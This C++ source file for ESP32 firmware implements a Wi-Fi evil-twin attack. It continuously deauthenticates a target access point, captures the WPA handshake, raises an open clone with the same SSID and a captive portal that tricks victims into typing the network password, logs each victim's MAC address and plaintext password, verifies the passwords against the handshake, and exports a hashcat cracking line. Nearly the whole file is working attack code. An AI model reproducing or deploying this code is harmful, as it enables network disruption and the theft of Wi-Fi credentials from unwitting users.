#include "eviltwin.h"
#include "config.h"
#include "handshake.h"
#include "net_raw.h"
#include "portal.h"
#include <WiFi.h>
#include "esp_wifi.h"
#include <LittleFS.h>
#include "freertos/FreeRTOS.h"
#include "freertos/semphr.h"

#define EVIDENCE_FILE "/evidence.log"
#define ET_CAPTURE_TIMEOUT_MS 600000UL   // 10-min ceiling; CAPTURE exits early the moment the target handshake is captured
#define ET_TWIN_DEAUTH_MS     40         // TWIN: strong, continuous deauth of the real AP, yet loose enough for the clone to accept associations
#define EV_MAX 16

// evidence result codes: reuse VerifyResult (0 correct, 1 wrong, 2 no-hs,
// 3 unsupported), plus RES_CAPTURED for "plaintext captured, not checked yet".
#define RES_CAPTURED 4

static EtPhase s_phase = ET_IDLE;
static String  s_bssid, s_ssid;
static uint8_t s_bssidBytes[6] = {0};        // target (real AP) BSSID, for capture filter
static uint8_t s_ch = 1;
static bool    s_capStarted = false;
static bool    s_cleanedUp = false;
static uint32_t s_capUntil = 0;

struct EvRow { uint32_t t; char mac[18]; char pass[64]; uint8_t res; };
static EvRow s_rows[EV_MAX];
static int   s_rowN = 0;

// The evidence table and handshake oracle are written from the loop task
// (etTick -> captureTick -> etOnHandshake) and from the AsyncTCP task
// (etHarvest/etVerify via /portal/submit and /api/eviltwin/*). Guard every
// access with a mutex so a reader never sees a torn s_rowN or half-written row,
// and two tasks never append at once. Created at static-init (the FreeRTOS
// scheduler is already running when Arduino's static ctors execute).
static SemaphoreHandle_t s_evMx = xSemaphoreCreateMutex();
struct EvGuard {
  bool held;
  EvGuard() : held(false) { if (s_evMx) held = (xSemaphoreTake(s_evMx, portMAX_DELAY) == pdTRUE); }
  ~EvGuard() { if (held) xSemaphoreGive(s_evMx); }
};

// The real target AP's captured 4-way handshake: the oracle that proves whether
// a typed/guessed password is the network's real one, and the hc22000 export.
static Handshake s_oracle;
static bool      s_haveOracle = false;

// ---- helpers ----
static const char* resStr(uint8_t r) {
  if (r == VERIFY_CORRECT)     return "correct";
  if (r == VERIFY_WRONG)       return "wrong";
  if (r == VERIFY_UNSUPPORTED) return "unsupported";
  if (r == RES_CAPTURED)       return "captured";
  return "unverified";
}

static String csvField(const char* v) {
  String s(v);
  if (s.indexOf(',') < 0 && s.indexOf('"') < 0 && s.indexOf('\n') < 0) return s;
  s.replace("\"", "\"\"");
  return "\"" + s + "\"";
}

static void appendHex(String& o, const uint8_t* b, size_t n) {
  static const char* H = "0123456789abcdef";
  for (size_t i = 0; i < n; i++) { o += H[b[i] >> 4]; o += H[b[i] & 0xf]; }
}

// ---- evidence ----
bool etHasHandshake() { return s_haveOracle; }

// Re-evaluate a harvested password against the handshake oracle (if present).
static uint8_t gradePass(const char* pass) {
  if (!s_haveOracle) return RES_CAPTURED;            // plaintext captured, unverified
  return (uint8_t)wpaVerify(pass, s_ssid.c_str(), s_oracle);
}

// Record a plaintext password typed into the captive portal, deduped by MAC.
void etHarvest(const String& mac, const String& pass) {
  if (pass.length() == 0) return;
  EvGuard g;
  // Dedup by MAC, but never collapse the "unknown station" placeholder: two
  // different unresolved victims would otherwise overwrite one another's row.
  bool known = !mac.equals("00:00:00:00:00:00");
  int idx = -1;
  if (known)
    for (int i = 0; i < s_rowN; i++)
      if (mac.equalsIgnoreCase(s_rows[i].mac)) { idx = i; break; }
  if (idx < 0) {
    if (s_rowN >= EV_MAX) return;
    idx = s_rowN++;
    s_rows[idx].t = millis();
    strlcpy(s_rows[idx].mac, mac.c_str(), sizeof(s_rows[idx].mac));
  }
  strlcpy(s_rows[idx].pass, pass.c_str(), sizeof(s_rows[idx].pass));
  s_rows[idx].res = gradePass(s_rows[idx].pass);
  if (s_rows[idx].res == VERIFY_CORRECT) s_phase = ET_FINISH;
  if (LittleFS.begin(true)) {
    File f = LittleFS.open(EVIDENCE_FILE, FILE_APPEND);
    if (f) { f.printf("%lu\t%s\t%s\t%s\n", (unsigned long)millis(), mac.c_str(),
                      pass.c_str(), resStr(s_rows[idx].res)); f.close(); }
  }
}

// Store the real-AP handshake as the oracle and re-grade harvested passwords.
void etOnHandshake(const Handshake& hs) {
  if (!hs.valid) return;
  EvGuard g;
  s_oracle = hs;
  s_haveOracle = true;
  for (int i = 0; i < s_rowN; i++) s_rows[i].res = gradePass(s_rows[i].pass);
  for (int i = 0; i < s_rowN; i++)
    if (s_rows[i].res == VERIFY_CORRECT) { s_phase = ET_FINISH; break; }
}

// Verify an operator-supplied candidate against the oracle. Marks any harvested
// row with that exact password; returns 1 if the candidate is the real password.
int etVerify(const String& candidate) {
  EvGuard g;
  if (!s_haveOracle) return 0;
  bool ok = wpaVerify(candidate.c_str(), s_ssid.c_str(), s_oracle) == VERIFY_CORRECT;
  for (int i = 0; i < s_rowN; i++)
    if (candidate.equals(s_rows[i].pass)) s_rows[i].res = ok ? VERIFY_CORRECT : VERIFY_WRONG;
  if (ok) s_phase = ET_FINISH;
  return ok ? 1 : 0;
}

// ---- public API ----
bool etStart(const String& bssid, const String& ssid, uint8_t ch) {
  uint8_t mac[6];
  if (!parseMac(bssid, mac)) return false;
  if (ch == 0 || ch > 14) return false;
  if (ssid.length() == 0 || ssid.length() > 32) return false;
  if (s_phase != ET_IDLE) {          // tear down any previous run first
    deauthStop();
    esp_wifi_set_promiscuous(false);
  }
  s_bssid = bssid;
  memcpy(s_bssidBytes, mac, 6);
  s_ssid = ssid;
  s_ch = ch;
  s_capStarted = false;
  s_cleanedUp = false;
  s_phase = ET_CAPTURE;
  s_haveOracle = false;               // fresh target -> drop any stale oracle
  hsReset();
  hsSetTarget(s_bssidBytes);          // capture only the real target AP's handshake
  return true;
}

EtPhase etPhase() { return s_phase; }

static void restoreControlAp() {
  WiFi.softAPdisconnect(false);
  WiFi.softAPConfig(IPAddress(192,168,4,1), IPAddress(192,168,4,1), IPAddress(255,255,255,0));
  if (strlen(AP_PASS_DEFAULT) >= 8) WiFi.softAP(AP_SSID_DEFAULT, AP_PASS_DEFAULT, AP_CHANNEL);
  else                              WiFi.softAP(AP_SSID_DEFAULT);
}

void etStop() {
  deauthStop();
  deauthSetInterval(100);                 // restore default rate for standalone deauth
  esp_wifi_set_promiscuous(false);
  if (portalRunning()) portalStop();      // TWIN: portal restores the control AP
  else                 restoreControlAp(); // CAPTURE: clone/portal not up yet
  esp_wifi_set_channel(AP_CHANNEL, WIFI_SECOND_CHAN_NONE);
  s_phase = ET_IDLE;
}

// ---- JSON / CSV / hc22000 ----
static const char* phaseStr() {
  switch (s_phase) {
    case ET_CAPTURE: return "capture";
    case ET_TWIN:    return "twin";
    case ET_FINISH:  return "finish";
    default:         return "idle";
  }
}

String etStatusJson() {
  EvGuard g;
  String o = "{";
  o += "\"phase\":\"" + String(phaseStr()) + "\",";
  o += "\"ssid\":\"" + s_ssid + "\",";
  o += "\"bssid\":\"" + s_bssid + "\",";
  o += "\"ch\":" + String(s_ch) + ",";
  o += "\"victims\":" + String(s_rowN) + ",";
  o += "\"handshake\":" + String(s_haveOracle ? "true" : "false") + ",";
  o += "\"running\":" + String(s_phase != ET_IDLE ? "true" : "false");
  o += "}";
  return o;
}

static String jsonEscape(const char* s) {
  String o;
  for (const char* p = s; *p; p++) {
    char c = *p;
    if      (c == '"')  o += "\\\"";
    else if (c == '\\') o += "\\\\";
    else if (c == '\n') o += "\\n";
    else if (c == '\r') o += "\\r";
    else if ((unsigned char)c < 0x20) { /* drop other control chars */ }
    else o += c;
  }
  return o;
}

String etEvidenceJson() {
  EvGuard g;
  String o = "{\"count\":" + String(s_rowN);
  o += ",\"handshake\":" + String(s_haveOracle ? "true" : "false") + ",\"rows\":[";
  for (int i = 0; i < s_rowN; i++) {
    if (i) o += ",";
    o += "{\"t\":" + String(s_rows[i].t);
    o += ",\"mac\":\"" + String(s_rows[i].mac) + "\"";
    o += ",\"pass\":\"" + jsonEscape(s_rows[i].pass) + "\"";
    o += ",\"result\":\"" + String(resStr(s_rows[i].res)) + "\"}";
  }
  o += "]}";
  return o;
}

size_t etEvidenceCsv(char* out, size_t cap) {
  if (cap == 0) return 0;
  EvGuard g;
  String o = "time_ms,sta_mac,password,result\n";
  for (int i = 0; i < s_rowN; i++) {
    o += String(s_rows[i].t) + "," + csvField(s_rows[i].mac) + "," +
         csvField(s_rows[i].pass) + "," + String(resStr(s_rows[i].res)) + "\n";
  }
  size_t n = o.length();
  if (n > cap - 1) n = cap - 1;
  memcpy(out, o.c_str(), n);
  out[n] = 0;
  return n;
}

// hashcat 22000 (WPA*02) line for the captured real-AP handshake oracle.
size_t etEvidenceHc22000(uint8_t* out, size_t cap) {
  if (cap == 0) return 0;
  EvGuard g;
  String o;
  if (s_haveOracle && s_oracle.valid) {
    const Handshake& h = s_oracle;
    o += "WPA*02*";
    appendHex(o, h.mic, 16);              o += "*";
    appendHex(o, h.apMac, 6);             o += "*";
    appendHex(o, h.staMac, 6);            o += "*";
    appendHex(o, (const uint8_t*)s_ssid.c_str(), s_ssid.length()); o += "*";
    appendHex(o, h.aNonce, 32);           o += "*";
    // hashcat 22000 wants the EAPOL frame with the MIC field (offset 81, 16 B)
    // zeroed, since that is how the MIC was originally computed.
    uint8_t eapol[256];
    size_t el = h.eapol2Len > sizeof(eapol) ? sizeof(eapol) : h.eapol2Len;
    memcpy(eapol, h.eapol2, el);
    if (el >= 81 + 16) memset(eapol + 81, 0, 16);
    appendHex(o, eapol, el);              o += "*00\n";
  }
  size_t n = o.length();
  if (n > cap - 1) n = cap - 1;
  memcpy(out, o.c_str(), n);
  out[n] = 0;
  return n;
}

void etEvidenceClear() {
  EvGuard g;
  s_rowN = 0;
  s_haveOracle = false;
  if (LittleFS.begin(true)) LittleFS.remove(EVIDENCE_FILE);
}

// ---- phase/radio state machine (hardware; exercised in live integration) ----
static void snifferCb(void* buf, wifi_promiscuous_pkt_type_t) {
  auto* p = (wifi_promiscuous_pkt_t*)buf;
  hsFeed(p->payload, p->rx_ctrl.sig_len);
}

static void startCapture() {
  // Claim the radio: a lingering general sniffer would otherwise keep its own
  // promiscuous callback / channel-hop and, when its timer expires, call
  // snifferStop() and tear down OUR promiscuous capture. Beacon spam just wastes
  // airtime on the target channel.
  snifferStop();
  beaconStop();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(snifferCb);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(s_ch, WIFI_SECOND_CHAN_NONE);
  deauthSetInterval(0);                        // aggressive: no clone yet, force reconnects
  deauthStart(s_bssid, s_ch, "", 0);          // broadcast, no time limit
  s_capUntil = millis() + ET_CAPTURE_TIMEOUT_MS;
}

static void enterTwin() {
  // Raise an OPEN clone with the SAME SSID + captive portal on the target
  // channel. When the (deauthed) victim joins the open clone, the phone's
  // captive-portal detection AUTO-OPENS a native-looking "enter the Wi-Fi
  // password" sheet; the typed password arrives in PLAINTEXT at /portal/submit.
  // Meanwhile promiscuous capture of the REAL AP's 4-way handshake keeps running
  // as the oracle that proves the typed/guessed password is the genuine one.
  esp_wifi_set_promiscuous(false);
  portalStart(s_ssid, "wifi", s_ch);           // open AP + captive DNS + native page
  delay(100);
  esp_wifi_set_channel(s_ch, WIFI_SECOND_CHAN_NONE);
  hsReset();
  hsSetTarget(s_bssidBytes);                    // keep filtering to the real target AP
  esp_wifi_set_promiscuous_rx_cb(snifferCb);
  esp_wifi_set_promiscuous(true);
  deauthSetInterval(ET_TWIN_DEAUTH_MS);        // strong + continuous: keep the real AP unusable so only the clone works
  deauthStart(s_bssid, s_ch, "", 0);          // no time limit -> runs until etStop()
  s_phase = ET_TWIN;
}

// Log a completed handshake only if it belongs to the TARGET real AP. The
// ANonce (real AP's M1) and the SNonce/MIC (a client's M2) are both received
// over the air when a deauthed client reconnects, so the pair is verifiable and
// crackable. The ESP32 cannot capture its own softAP's M1, so the clone is a
// social-engineering / SSID-merge layer, never the capture source.
static void captureTick() {
  if (!hsHave()) return;
  if (memcmp(hsGet().apMac, s_bssidBytes, 6) == 0) etOnHandshake(hsGet());
  hsReset();                                   // ready for the next client
}

void etTick() {
  if (s_phase == ET_CAPTURE) {
    if (!s_capStarted) { startCapture(); s_capStarted = true; }
    captureTick();
    // Raise the clone the MOMENT the handshake is captured; otherwise after the
    // 10-min aggressive-kick window so we don't deauth the real AP forever.
    if (etHasHandshake() || (s_capUntil && millis() > s_capUntil)) enterTwin();
  } else if (s_phase == ET_TWIN) {
    captureTick();
  } else if (s_phase == ET_FINISH) {
    if (!s_cleanedUp) { deauthStop(); s_cleanedUp = true; }
  }
}

#ifdef PIO_UNIT_TESTING
void etSetPhaseForTest(EtPhase p) { s_phase = p; }
#endif
